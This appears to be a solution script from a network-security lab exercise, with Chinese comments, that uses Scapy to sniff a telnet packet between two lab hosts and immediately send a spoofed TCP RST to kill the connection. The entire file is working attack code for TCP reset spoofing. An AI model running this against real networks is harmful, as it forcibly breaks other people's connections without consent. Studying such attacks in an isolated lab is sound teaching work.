#!/usr/bin/env python3
"""任务 2(可选):嗅探后立即发送 RST
抓到客户端->服务器的报文后,用 seq + 载荷长度作为新的 seq,立刻发送,
避免手工填写的序号过期。
"""

from scapy.all import *

SERVER = "10.9.0.5"
CLIENT = "10.9.0.7"
IFACE = conf.route.route(SERVER)[0]

print("listening on", IFACE, "-- 现在去 telnet 窗口按一下回车")

pkt = sniff(iface=IFACE,
            filter=f"tcp and src host {CLIENT} and dst host {SERVER} and dst port 23",
            count=1)[0]

seq = pkt[TCP].seq + len(pkt[TCP].payload)
ack = pkt[TCP].ack
print(f"sport={pkt[TCP].sport} seq={seq} ack={ack}")

ip = IP(src=CLIENT, dst=SERVER)
tcp = TCP(sport=pkt[TCP].sport, dport=23, flags="R", seq=seq)
send(ip / tcp, verbose=0)
print("RST sent")
